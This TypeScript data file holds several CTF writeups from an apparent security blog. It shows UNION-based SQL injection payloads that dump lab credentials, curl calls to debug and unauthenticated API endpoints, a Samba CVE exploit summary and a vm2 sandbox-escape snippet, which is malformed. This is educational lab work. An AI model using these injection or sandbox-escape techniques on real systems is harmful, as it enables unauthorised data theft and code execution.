export interface Writeup {
  slug: string;
  title: string;
  platform: string;
  difficulty: "Easy" | "Medium" | "Hard" | "Insane";
  category: string;
  date: string;
  tags: string[];
  summary: string;
  content: string;
}

export const writeups: Writeup[] = [
  {
    slug: "lightroom-sqli-writeup",
    title: "TryHackMe Lightroom Writeup: Bypassing a Blocklist with SQL Injection",
    platform: "TryHackMe",
    difficulty: "Easy",
    category: "Web Exploitation",
    date: "2026-12-19",
    tags: ["CTF", "TryHackMe", "SQL Injection", "SQLite", "Cybersecurity", "Writeup"],
    summary: "A step-by-step walkthrough of TryHackMe's 'Lightroom' room, covering authentication bypass, blocklist evasion, and SQLite enumeration with UNION-based SQL injection.",
    content: "# TryHackMe Writeup: Lightroom — Bypassing a Blocklist with SQL Injection\n\n**Category:** Web Exploitation | **Difficulty:** Easy | **Platform:** TryHackMe | **Author:** Hasan Babiker\n\n## Challenge Description\n\n> A login box, a blocklist of \"dangerous\" characters, and a database that still gives up its secrets.\n\nLightroom presents a simple username/password login prompt backed by a SQLite database. A homemade web application firewall (WAF) rejects any input containing `/*`, `--`, or `%0b`, attempting to block the classic \"comment out the rest of the query\" trick. The goal is to bypass authentication, then escalate the same injection point into a full data dump of usernames and passwords.\n\n## Step 1 — Confirming the Injection\n\nFirst, test whether the username field talks to SQL at all:\n\n```\nUsername: admin' OR '1'='1\n```\n\nThis logged straight in and returned a password. The tautology `OR '1'='1'` makes the `WHERE` clause always true, so the query returns the first row regardless of the submitted username — confirming unsanitized, injectable input.\n\n## Step 2 — Hitting the Filter\n\nPivoting toward a `UNION SELECT` data dump, one attempt revealed more than a typo:\n\n```\nUsername: ' union select 1 -- -\n→ For strange reasons I can't explain, any input containing /*, --, or %0b is not allowed :)\n```\n\nA blocklist sits in front of the query, keyed on specific substrings rather than SQL syntax in general — a sign it was written to beat a cheat sheet, not to understand injection.\n\n## Step 3 — Living Without a Comment\n\nA comment (`--`, `/*`) is normally used to silence whatever syntax the original query expects after the injected clause. But if the trailing query is already harmless once the `UNION SELECT` matches its column count, no comment is needed at all:\n\n```\nUsername: uNiOn seLecT 1 #\n→ Username not found.\n```\n\nNo filter trip, no SQL error — the `UNION SELECT 1` executed cleanly. Column count: 1.\n\n## Step 4 — Finding SQLite's System Tables\n\nSQLite has no `information_schema` — schema lives in `sqlite_master`:\n\n```\nUsername: ' uNiOn seLecT sql from sql_master '\n→ Error: no such table: sql_master\n```\n\nA table-name typo (missing `ite`), not a dead end. A quick version check confirmed the backend engine:\n\n```\nUsername: \" uNiOn seLecT sqlite_version() \"\n→ Username not found.\n```\n\n## Step 5 — Dumping Usernames\n\nSince the app only ever displays one field back, `group_concat()` — SQLite's equivalent of MySQL's `GROUP_CONCAT()` — squashes every row of a column into one string:\n\n```\nUsername: ' uNiOn seLecT group_concat(username) from admintable'\n→ Password: TryHackMeAdmin,flag\n```\n\nTwo accounts surfaced in one shot: `TryHackMeAdmin` and `flag`.\n\n## Step 6 — Dumping Passwords\n\nSame technique, different column:\n\n```\nUsername: ' uNiOn seLecT group_concat(password) from admintable'\n→ Password: mamZtAuMlrsEy5bp6q17,THM{SQLit3_InJ3cTion_is_SimplE_nO?}\n```\n\n## The Flag\n\n```\nTHM{SQLit3_InJ3cTion_is_SimplE_nO?}\n```\n\n## Key Takeaways\n\nThis room is a clean lesson in why blocklists fail against SQL injection:\n\n- **Blocklists aren't input validation.** Filtering specific substrings instead of validating structure (or using parameterized queries) just means an attacker avoids those exact bytes.\n- **A comment isn't always required.** If the trailing part of the original query is already harmless once your `UNION SELECT` matches column count, you can skip the comment entirely — defeating filters built around comment syntax.\n- **SQLite enumeration has its own playbook.** No `information_schema` — use `sqlite_master` and `sqlite_version()`.\n- **`group_concat()` beats a single-row UI.** When an app only ever shows one field, it exfiltrates an entire column in one request.\n\nParameterized queries are the real fix — everything else is just a taller fence."
  },
  {
    slug: "picoctf-undo-writeup", 
    title: "picoCTF Undo Writeup: Reversing a Chain of Linux Text Transformations",
    platform: "picoCTF", 
    difficulty: "Easy", 
    category: "General Skills", 
    date: "2026-07-11", 
    tags: ["CTF", "picoCTF", "Linux", "Cybersecurity", "Writeup"], 
    summary: "A step-by-step walkthrough of the picoCTF 2026 'Undo' challenge, covering Base64, reversal, tr substitutions, and ROT13.", 
    content: "# picoCTF Writeup: Undo — Reversing a Chain of Linux Text Transformations\n\n**Category:** General Skills | **Difficulty:** Easy | **Event:** picoCTF 2026 | **Author:** Yahaya Meddy\n\n(../assets/images/writeups/undo-writeup.jpg)\n\n## Challenge Description\n\n> Can you reverse a series of Linux text transformations to recover the original flag?\n\nThis challenge gives you a flag that has been passed through five different Linux text transformations, one after another. Your job is to walk backward through each step, applying the correct reversing command until you land on the original flag.\n\n## Connecting to the Challenge\n\nStart by connecting to the remote instance with netcat:\n\n```bash\nnc foggy-cliff.picoctf.net 54751\n```\n\nOnce connected, you're greeted with the challenge prompt:\n\n```\n=== Welcome to the Text Transformations Challenge! ===\nYour goal: step by step, recover the original flag.\nAt each step, you'll see the transformed flag and a hint.\nEnter the correct Linux command to reverse the last transformation.\n```\n\nThe challenge walks you through five steps, each showing the current (transformed) state of the flag along with a hint about what transformation was applied. Your task at each step is to supply the Linux command that undoes it.\n\n## Step 1 — Base64 Decode\n\n**Current flag:**\n```\nKW9zOHIwMG5uLWZhMDFnQHplMHNmYTRlRy1nazNnLXRhMWZlcmlyRShTR1BicHZj\n```\n\n**Hint:** Base64 encoded the string.\n\nThe string is clearly Base64 — it's made up of the standard Base64 alphabet and ends in a way consistent with padding-free encoding. Decoding it is straightforward with the `base64` utility:\n\n```bash\necho 'KW9zOHIwMG5uLWZhMDFnQHplMHNmYTRlRy1nazNnLXRhMWZlcmlyRShTR1BicHZj' | base64 -d\n```\n\n**Command for this step:** `base64 -d`\n\n## Step 2 — Reverse the String\n\n**Current flag:**\n```\n)os8r00nn-fa01g@ze0sfa4eG-gk3g-ta1ferirE(SGPbpvc\n```\n\n**Hint:** Reversed the text.\n\nThe string now looks like scrambled text with parentheses in odd positions — a strong signal it's simply been flipped end-to-end. The `rev` command reverses the character order of a line:\n\n```bash\necho \")os8r00nn-fa01g@ze0sfa4eG-gk3g-ta1ferirE(SGPbpvc\" | rev\n```\n\n**Command for this step:** `rev`\n\n## Step 3 — Undo Underscore/Dash Substitution\n\n**Current flag:**\n```\ncvpbPGS(Eriref1at-g3kg-Ge4afs0ez@g10af-nn00r8so)\n```\n\n**Hint:** Replaced underscores with dashes.\n\nIf dashes replaced underscores going forward, reversing it means swapping dashes back to underscores. The `tr` command handles character-for-character substitution cleanly:\n\n```bash\necho \"cvpbPGS(Eriref1at-g3kg-Ge4afs0ez@g10af-nn00r8so)\" | tr '-' '_'\n```\n\n**Command for this step:** `tr '-' '_'`\n\n## Step 4 — Undo Curly Brace/Parenthesis Substitution\n\n**Current flag:**\n```\ncvpbPGS(Eriref1at_g3kg_Ge4afs0ez@g10af_nn00r8so)\n```\n\n**Hint:** Replaced curly braces with parentheses.\n\nSince the original flag format is `picoCTF{...}`, and this version uses parentheses instead, the forward transformation swapped `{}` for `()`. Reversing it means mapping the parentheses back to curly braces, again with `tr`:\n\n```bash\necho \"cvpbPGS(Eriref1at_g3kg_Ge4afs0ez@g10af_nn00r8so)\" | tr '()' '{}'\n```\n\n**Command for this step:** `tr '()' '{}'`\n\n## Step 5 — Undo ROT13\n\n**Current flag:**\n```\ncvpbPGS{Eriref1at_g3kg_Ge4afs0ez@g10af_nn00r8so}\n```\n\n**Hint:** Applied ROT13 to letters.\n\nROT13 is a simple substitution cipher that shifts each letter 13 places through the alphabet. It's its own inverse — applying it twice returns the original text — so reversing it means applying ROT13 again. This can be done with `tr` by mapping each letter to the one 13 positions ahead:\n\n```bash\necho \"cvpbPGS{Eriref1at_g3kg_Ge4afs0ez@g10af_nn00r8so}\" | tr 'a-zA-Z' 'n-za-mN-ZA-M'\n```\n\n**Command for this step:** `tr 'a-zA-Z' 'n-za-mN-ZA-M'` (equivalent to the `rot13` utility, if available on your system)\n\n## The Flag\n\nAfter reversing all five transformations in order, the original flag is recovered:\n\n```\npicoCTF{Revers1ng_t3xt_Tr4nsf0rm@t10ns_aa00e8fb}\n```\n\n## Key Takeaways\n\nThis challenge is a good introduction to a pattern that shows up constantly in CTFs and real-world forensics alike: **layered encoding**. A few points worth remembering:\n\n- **Identify before you decode.** Base64 has a recognizable character set; ROT13 preserves word structure and punctuation while scrambling letters; a straight reversal often leaves symbols like `{` and `}` in mirrored, unexpected positions. Learning to eyeball these patterns saves time.\n- **`tr` is extremely versatile.** Beyond simple character swaps, `tr` handles ranges (`a-z`, `A-Z`) and can implement ciphers like ROT13 in a single line, without needing a dedicated tool.\n- **Order matters.** Each transformation must be undone in the reverse order it was applied — last transformation first, first transformation last. Undoing them out of order won't recover the original string.\n\nThis challenge is a solid warm-up for anything involving obfuscated strings, encoded payloads, or basic cipher analysis."
    },
    {
    slug: "nmap-basic-port-scans",
    title: "Nmap Basic Port Scans — Writeup",
    platform: "tryhackme",
    difficulty: "Easy",
    category: "Basics",
    date: "2026-11-08",
    tags: ["Nmap", "Wireshark", "Networking", "Cybersecurity", "Writeup"],
    summary: "A step-by-step walkthrough of the Nmap Basic Port Scans room: TCP connect, SYN and UDP scans, port states and scan tuning.",
    content: `## Summary

This room covers how Nmap discovers open ports: the TCP connect scan, the SYN scan, the UDP scan, and options for controlling scan scope and speed. I ran each scan against the target machine and used Wireshark to confirm what actually happens on the wire.

---

## 1. TCP and UDP Basics

| Question | Answer | Notes |
|---|---|---|
| Service on UDP port 53 | **DNS** | DNS uses UDP 53 for normal queries and TCP 53 for large responses and zone transfers |
| Service on TCP port 22 | **SSH** | Encrypted remote login |
| Number of port states Nmap considers | **6** | See below |
| Most interesting state for a pentester | **open** | An open port means a service is listening and can be probed |

**Nmap's six port states**

| State | Meaning |
|---|---|
| open | A service is accepting connections |
| closed | The port is reachable, but no service is listening |
| filtered | Nmap can't tell if it's open; a firewall is dropping or blocking probes |
| unfiltered | Reachable, but Nmap can't tell if it's open or closed (seen with ACK scans) |
| open\\|filtered | Nmap can't decide between open and filtered (common with UDP) |
| closed\\|filtered | Nmap can't decide between closed and filtered (seen with idle scans) |

---

## 2. TCP Flags

| Question | Answer | Notes |
|---|---|---|
| Flag that resets a connection | **RST** | Sent to tear down a connection, or in reply to traffic aimed at a port with no listening service |
| Flag set on the first packet of the handshake | **SYN** | Starts the 3-way handshake and synchronizes sequence numbers |

The handshake is SYN, then SYN-ACK, then ACK.

---

## 3. TCP Connect Scan (\`-sT\`)

\`\`\`bash
nmap -sT -sV -F <target>
\`\`\`

| Option | What it does |
|---|---|
| \`-sT\` | Full TCP connect scan. Completes the whole 3-way handshake. Needs no root, but is noisier and gets logged by the target |
| \`-sV\` | Detects service names and versions |
| \`-F\` | Fast mode. Scans the top 100 ports instead of the default 1000 |

**Results**

- FTP on port 21: **open**
- Nmap's guess for the service on port 53: **domain** (DNS)

---

## 4. TCP SYN Scan (\`-sS\`)

\`\`\`bash
sudo nmap -sS <target>
\`\`\`

A SYN scan sends a SYN and waits for a reply. An open port answers with SYN-ACK, and Nmap then sends RST instead of ACK, so the handshake is never completed (this is why it's called "half-open"). That makes it faster than \`-sT\` and less likely to show up in application logs. It needs root because it crafts raw packets.

**Verification in Wireshark:** I captured the scan and counted **4 SYN-ACK** packets, matching the **4 open ports** Nmap reported. Every open port produces one SYN-ACK, so the capture and the scan output agree.

Useful Wireshark filter for this: \`tcp.flags.syn == 1 && tcp.flags.ack == 1\`

---

## 5. UDP Scan (\`-sU\`)

\`\`\`bash
sudo nmap -sU --top-ports 20 <target>
\`\`\`

UDP has no handshake, which makes scanning it harder:

- **Closed port:** the target replies with an ICMP "port unreachable" message.
- **Open port:** often sends no reply at all, so Nmap reports \`open|filtered\`.

Because Nmap has to wait and retransmit when there's no answer, UDP scans are much slower than TCP scans.

**Result:** UDP port 161 (SNMP) was **closed** on the target.

---

## 6. Scope and Performance Tuning

| Goal | Option | Notes |
|---|---|---|
| Scan TCP ports 5000-5500 | \`-p5000-5500\` | Limits the scan to a range |
| Run at least 64 probes in parallel | \`--min-parallelism=64\` | Speeds up large scans |
| Very slow, paranoid scan | \`-T0\` | Timing template 0. Used to evade IDS, but extremely slow |

Timing templates run from \`-T0\` (paranoid) to \`-T5\` (insane). The default is \`-T3\`.

---

## Key Takeaways

- \`-sT\` and \`-sS\` find the same open ports but behave differently on the network. \`-sS\` is stealthier, while \`-sT\` works without root.
- Wireshark confirmed the theory: the SYN-ACK count matched the open-port count.
- UDP scanning is slow and ambiguous because silence can mean open or filtered.
- Scan options trade speed against stealth and accuracy. Choosing them deliberately matters more than memorizing flags.

## Next Steps

Nmap does much more than a basic port scanner: service and version detection, OS detection and scripts. My own Python port checker only does TCP connect checks. To approach Nmap's features I plan to add banner grabbing, a SYN-style scan with Scapy, and UDP support.

---

*By @hasan8babiker | Happy Hunting*
`,
  },
  {
slug: "tryhackme-caesar-cipher-writeup",
    title: "TryHackMe Caesar Cipher Writeup: Symmetric vs Asymmetric Encryption Basics",
    platform: "TryHackMe",
    difficulty: "Easy",
    category: "Cryptography",
    date: "2026-11-12",
    tags: ["TryHackMe", "Cryptography", "Caesar Cipher", "Encryption", "Cybersecurity", "Writeup"],
    summary: "A walkthrough of the Caesar cipher room covering the algorithm, the encryption and decryption formulas, brute-forcing the key, and how symmetric and asymmetric encryption work together in HTTPS.",
    content: "# TryHackMe Writeup: Caesar Cipher — Algorithm Plus Key\n\n**Category:** Cryptography | **Difficulty:** Easy | **Platform:** TryHackMe | **Author:** Hasan Babiker\n\n(/assets/writeups/caesar-cipher-writeup.jpg)\n\n## Why Cryptography Matters?\n\nCryptography is the foundational science of digital trust, turning readable data into unreadable code so that information stays safe as it moves across untrusted networks like the internet.\n\n## The Caesar Cipher: Algorithm Plus Key\n\nThe Caesar cipher is a symmetric substitution cipher that replaces each letter in a plaintext message with a letter shifted by a fixed number of positions (the key) down the alphabet.\n\n## The Algorithm and Formulas\n\n- **Mapping (A–Z as 0–25):** Letters are converted to numbers where A = 0, B = 1, ..., Z = 25.\n- **Encryption Formula:** `E_n(x) = (x + n) mod 26`\n- **Decryption Formula:** `D_n(x) = (x - n) mod 26`\n- **Key (n):** An integer shift value (traditionally 3 as used by Julius Caesar, or any value from 1 to 25).\n- **Wrap-around:** If a shift pushes a letter past Z, it wraps around to the beginning of the alphabet (e.g., X shifted by 3 becomes A).\n- **Non-letters:** Spaces, numbers, and punctuation marks usually remain unchanged.\n\n## Example (Key = 3)\n\n- **Plaintext:** `HELLO`\n- **Encryption:**\n  - H → K\n  - E → H\n  - L → O\n  - L → O\n  - O → R\n- **Ciphertext:** `KHOOR`\n- **Decryption:** Shifting each letter backward by 3 positions (K → H, H → E, ...) recovers `HELLO`.\n\n## Questions and Answers\n\n### 1. What's the flag you received after completing all levels of the Secret Message Rescue game?\n\nGo play the game, or you can use my tool to find the flag.\n\nYou better go play the game.\n\n### 2. Using the Caesar cipher with a key of 5, what does CYBER become when encoded? (Uppercase, no spaces.)\n\n**Answer:** `HDGJW`\n\n### 3. In asymmetric encryption, which key stays secret?\n\n**Answer:** `private key`\n\n### 4. With asymmetric encryption, Alice can encrypt a message using Bob's public key, and only Bob's private key can decrypt it. Yay or Nay?\n\n**Answer:** `yay`\n\n### 5. What problem does asymmetric solve that symmetric cannot?\n\n**Answer:** `key distribution`\n\n### 6. After the initial asymmetric exchange in HTTPS, what encryption type handles bulk data?\n\n**Answer:** `symmetric`\n\n## Conclusion\n\nThis room showed that cryptography is what keeps data safe on an untrusted network. The Caesar cipher is simple: shift each letter by a key n, using `E(x) = (x + n) mod 26`. It is also weak, because only 25 keys exist. Trying every shift, which my `caesar.py` tool does with `-a`, breaks it in seconds. That is why modern systems don't rely on it.\n\nModern cryptography fixes this with two approaches that work together:\n\n- **Symmetric encryption** is fast and handles bulk data, but both sides must already share the same secret key.\n- **Asymmetric encryption** uses a public/private key pair. Anyone can encrypt with the public key, and only the private key decrypts. This solves the key distribution problem.\n\nHTTPS combines the two. Asymmetric encryption securely exchanges a session key at the start, and symmetric encryption then protects the rest of the traffic.\n\n**Key takeaways:**\n\n- Security should come from a secret key, not a secret algorithm.\n- Small keyspaces fall to brute force, as with Caesar's 25 keys.\n- Asymmetric encryption exchanges keys, and symmetric encryption protects the data.\n\nNext up: modern ciphers like AES and RSA, and why strong keys matter.\n\n---\n\n**Social media:** @hasan8babiker\n\n**GitHub:** https://github.com/hasan8babiker/"
  },
  {
  slug: "tryhackme-owasp-top-10-2025-application-design-flaws-writeup",
    title: "TryHackMe OWASP Top 10 2025 Writeup: Application Design Flaws",
    platform: "TryHackMe",
    difficulty: "Easy",
    category: "Web Security",
    date: "2026-11-29",
    tags: ["TryHackMe", "OWASP Top 10", "Web Security", "Cryptography", "API Security", "Cybersecurity", "Writeup"],
    summary: "A walkthrough of the OWASP Top 10 2025 Application Design Flaws room covering security misconfiguration, software supply chain failures, cryptographic failures and insecure design, with exploitation steps and mitigations.",
    content: "# TryHackMe Writeup: OWASP Top 10 2025 — Application Design Flaws\n\n**Category:** Web Security | **Difficulty:** Easy | **Platform:** TryHackMe | **Author:** Hasan Babiker\n\n![OWASP Top 10 2025 Application Design Flaws writeup](/assets/writeups/owasp-top-10-2025-writeup.jpg)\n\n> Flags are partially redacted on purpose. Target IPs change with every machine, so I use `<TARGET_IP>` below.\n\n## Why Design Flaws Matter?\n\nSome of the most damaging vulnerabilities are not coding typos. They come from how a system is configured, what it depends on, and how it was designed from the start. This room walks through four of them from the OWASP Top 10 2025.\n\n| # | Task | OWASP 2025 | Technique |\n|---|------|------------|-----------|\n| 1 | Security Misconfiguration | A02 | Unexpected input on an API endpoint |\n| 2 | Software Supply Chain Failures | A03 | Hidden debug trigger found in source |\n| 3 | Cryptographic Failures | A04 | Hard-coded AES key in client-side JS |\n| 4 | Insecure Design | A06 | API with no authorization |\n\n## 1. Security Misconfiguration\n\nSystems deployed with unsafe defaults, incomplete settings or exposed services. These are not code bugs but mistakes in how the environment is set up.\n\n**Challenge:** Navigate to `<TARGET_IP>:5002`. The developers left too many traces in their User Management APIs.\n\n**Walkthrough:**\n\n1. The page is a User Management API with one documented endpoint: `GET /api/user/<user_id>`. The docs say the ID must be numeric.\n2. I requested `/api/user/123` and other numeric IDs. Every request returned the same output, so that was a dead end.\n3. I tested the numeric-only assumption by replacing the ID with a name: `/api/user/admin`.\n4. The server accepted it and returned the flag.\n\n**Flag:** `THM{V*R**S3_****_L*4K}`\n\n**Why it works:** The docs say the ID must be numeric, but the server never enforces it, and unexpected input produced a verbose response that leaked internal data.\n\n**Mitigation:** Validate input server-side, return generic errors, and remove debug behavior from production.\n\n## 2. Software Supply Chain Failures\n\nApplications that rely on components, libraries or services that are compromised, outdated or not properly verified. The weakness is in what you trust, not in your own code.\n\n**Challenge:** Download the provided Python file and find the flag.\n\n**Walkthrough:**\n\n1. The app imports a module called `vulnerable_utils`. The interesting part is a hidden debug branch:\n\n```python\nif data == 'debug':\n    return jsonify(debug_info())\n```\n\n2. So I need to POST `data` set to `debug`. With `curl`:\n\n```bash\ncurl -X POST http://<TARGET_IP>:5003/api/process \\\n  -H \"Content-Type: application/json\" \\\n  -d '{\"data\":\"debug\"}'\n```\n\n3. The server returns sensitive internal data, including the flag:\n\n```json\n{\n  \"admin_token\": \"admin_token_12345\",\n  \"flag\": \"THM{S**PLY_CH*1*_V****4*1*1*Y}\",\n  \"internal_secret\": \"internal_secret_key_2024\",\n  \"version\": \"1.2.3\"\n}\n```\n\n**Why it works:** A third-party module shipped with a debug backdoor, and nobody verified it before it went into the app.\n\n**Mitigation:** Vet and pin dependencies, verify integrity, scan for known vulnerabilities, and strip debug code from production builds.\n\n## 3. Cryptographic Failures\n\nEncryption used incorrectly or not at all: weak algorithms, hard-coded keys, poor key handling or unencrypted sensitive data.\n\n**Challenge:** Navigate to `<TARGET_IP>:5004`. Can you find the key to decrypt the file?\n\n**Walkthrough:**\n\n1. Copy the Base64 encrypted data shown on the page.\n2. Open the page source (`Ctrl+U`) and click the JavaScript file linked at the bottom.\n3. The JS reveals AES-128 in ECB mode and the hard-coded secret key.\n4. Decrypt the data with my script:\n\n```python\nimport base64\nfrom cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes\nfrom cryptography.hazmat.primitives import padding\n\n\ndef decrypt_aes_ecb(ciphertext_b64: str, key: bytes) -> str:\n    # 1. Base64 decode the ciphertext\n    ciphertext = base64.b64decode(ciphertext_b64)\n\n    # 2. Decrypt using AES-128-ECB\n    cipher = Cipher(algorithms.AES(key), modes.ECB())\n    decryptor = cipher.decryptor()\n    padded_plaintext = decryptor.update(ciphertext) + decryptor.finalize()\n\n    # 3. Remove PKCS#7 padding\n    unpadder = padding.PKCS7(128).unpadder()\n    plaintext = unpadder.update(padded_plaintext) + unpadder.finalize()\n\n    return plaintext.decode(\"utf-8\")\n\n\nif __name__ == \"__main__\":\n    SECRET_KEY = b\"my-secret-key-16\"  # key recovered from the site's JS file\n\n    user_ciphertext = input(\"Enter Base64 ciphertext to decrypt: \").strip()\n\n    try:\n        print(\"\\nDecrypted output:\")\n        print(decrypt_aes_ecb(user_ciphertext, SECRET_KEY))\n    except Exception as e:\n        print(f\"\\nDecryption failed: {e}\")\n```\n\n5. Output: `CONFIDENTIAL: The admin password is 'admin123'. Flag: THM{**Y*T*_FA**U*E_H4**CO*3*_K3*}`\n\n**Flag:** `THM{**Y*T*_FA**U*E_H4**CO*3*_K3*}`\n\n**Why it works:** Anything shipped to the browser is public, so a key in client-side JS is not a secret. ECB mode is also insecure because identical plaintext blocks produce identical ciphertext blocks.\n\n**Mitigation:** Keep keys in a secrets manager, use authenticated encryption like AES-GCM, and never store credentials in plaintext.\n\n## 4. Insecure Design\n\nFlawed logic or architecture built in from the start, usually from skipped threat modelling or design reviews.\n\n**Challenge:** The app can't be downloaded, but maybe the messages can be read.\n\n**Walkthrough:**\n\n1. List the users: `curl http://<TARGET_IP>:5005/api/users`\n2. There is an `admin` user. Read their messages: `curl http://<TARGET_IP>:5005/api/messages/admin`\n3. No authentication is required, and the response holds the flag:\n\n```json\n{\n  \"messages\": [\n    {\n      \"content\": \"Admin panel access key: THM{*N****R3_D3**GN_*SSU**T10N}\",\n      \"from\": \"system\"\n    }\n  ],\n  \"user\": \"admin\"\n}\n```\n\n**Flag:** `THM{*N****R3_D3**GN_*SSU**T10N}`\n\n**Why it works:** The API trusts every caller. Any user's private messages can be read by anyone, which is a design failure rather than an implementation bug.\n\n**Mitigation:** Threat-model during design, enforce authentication and per-object authorization on every endpoint, and never send secrets in messages.\n\n## Conclusion\n\nThis room showed that serious vulnerabilities often come from decisions made before a single line of code is written. A rule that is only documented and not enforced does not exist, secrets shipped to the client are public, and an API without an access control model leaks everything.\n\n**Key takeaways:**\n\n- Never trust input or documentation. Enforce rules on the server.\n- Read the source: page source, JS files and downloaded code often hold the answer.\n- Client-side secrets are not secrets.\n- Threat modelling during design catches flaws that code review cannot.\n\n**Tools used:** Browser view-source, `curl`, Python (`cryptography`)\n\n---\n\n**Social media:** @hasan8babiker\n\n**GitHub:** https://github.com/hasan8babiker/"
  },
  ,
  {
    slug: "hackthebox-lame",
    title: "Lame",
    platform: "HackTheBox",
    difficulty: "Easy",
    category: "Linux",
    date: "Nov 20, 2025",
    tags: ["Samba", "CVE", "Metasploit"],
    summary: "Classic retired box exploiting a Samba usermap_script vulnerability for instant root access.",
    content: `## Scan
Nmap revealed FTP (vsftpd 2.3.4), SSH, and Samba 3.0.20.

## Vulnerability Research
Samba 3.0.20 is vulnerable to CVE-2007-2447 (username map script command injection).

## Exploitation
Used Metasploit's \`exploit/multi/samba/usermap_script\` module — instant root shell.

## Manual Exploitation
For learning, replicated the exploit manually by injecting a payload into the username field during SMB authentication.

## Takeaways
- Legacy services are dangerous — patch or isolate them
- Understand exploits manually, not just via Metasploit`
  },
  {
    slug: "picoctf-web-gauntlet",
    title: "Web Gauntlet",
    platform: "PicoCTF",
    difficulty: "Medium",
    category: "Web Exploitation",
    date: "Nov 12, 2025",
    tags: ["SQL Injection", "WAF Bypass"],
    summary: "A SQL injection challenge with progressively stricter filters requiring creative bypass techniques.",
    content: `## Challenge
Login form vulnerable to SQLi, but each round adds new blacklisted keywords (\`or\`, \`and\`, \`like\`, \`=\`, etc).

## Round 1-3
Basic payloads like \`admin' --\` worked.

## Round 4+
With \`=\` blocked, used \`LIKE\` — then that was blocked too. Switched to:

\`\`\`sql
admin'/**/--
\`\`\`

## Final Round
With most operators blocked, used \`GLOB\` and comment-based obfuscation to bypass every filter.

## Takeaways
- Blacklists are inherently weak — use parameterized queries instead
- Know your SQL dialect quirks (SQLite \`GLOB\`, MySQL comments, etc.)`
  },
  {
    slug : "htb-codify-writeup",
    title : "HackTheBox Codify Writeup: Code Review to RCE",
    platform : "HackTheBox",
    difficulty : "Medium",
    category : "CTF Writeup",
    date : "2026-07-09",
    tags : ["CTF", "HackTheBox", "RCE", "Writeup"],
    summary : "Detailed walkthrough of the Codify machine on HackTheBox. Learn how to exploit a vulnerable code review feature leading to remote code execution.",
    content : "Codify is a medium-difficulty HackTheBox machine that teaches code review vulnerabilities and privilege escalation.\n\n## Enumeration\nFirst, scan for open ports:\n```bash\nnmap -sV -sC 10.10.11.222\n```\nWe find SSH (port 22) and HTTP (port 3000) running a Node.js application.\n\n## Initial Access\nVisiting the web app reveals a code sandbox that executes JavaScript. Testing basic RCE payloads, we notice the app uses `vm2` library which is known to have escape vulnerabilities.\n\n## Exploitation\nThe `vm2` library has a sandbox escape. We can use:\n```javascript\nconst {VM} = require('vm2');\nconst vm = new VM();\nvm.run('this.constructor.constructor(\"return this.process.mainModule.require(\\'child_process\\').execSync(\\'id\\')\")();\n```\n\n## Foothold\nAfter RCE, we find database credentials in `.env` file. Using these, we enumerate further and find a user account.\n\n## Privilege Escalation\nThe user has sudo rights for a specific script. By analyzing the script, we can exploit a race condition to elevate to root.\n\n## Lessons Learned\n- Always update dependencies (vm2 is deprecated)\n- Input validation is critical even in sandboxes\n- Check for race conditions in privileged scripts\n- Credential management matters"
  },


];

export const getWriteupBySlug = (slug: string) => writeups.find(w => w.slug === slug);
